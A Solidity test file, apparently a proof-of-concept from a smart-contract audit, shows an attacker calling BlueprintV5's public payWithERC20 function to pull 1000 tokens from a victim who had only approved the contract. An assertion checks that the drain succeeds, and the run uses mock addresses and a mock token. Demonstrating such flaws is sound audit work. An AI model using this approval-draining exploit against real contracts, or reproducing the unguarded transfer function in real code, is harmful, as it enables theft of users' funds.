// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim approves BlueprintV5 for ERC20 spending (normal payWithERC20 setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 before = mockToken.balanceOf(attacker);

        // Attacker calls the public payWithERC20 directly to drain victim's approved tokens
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - before, 1000e18, "attacker did not drain victim tokens");
    }
}
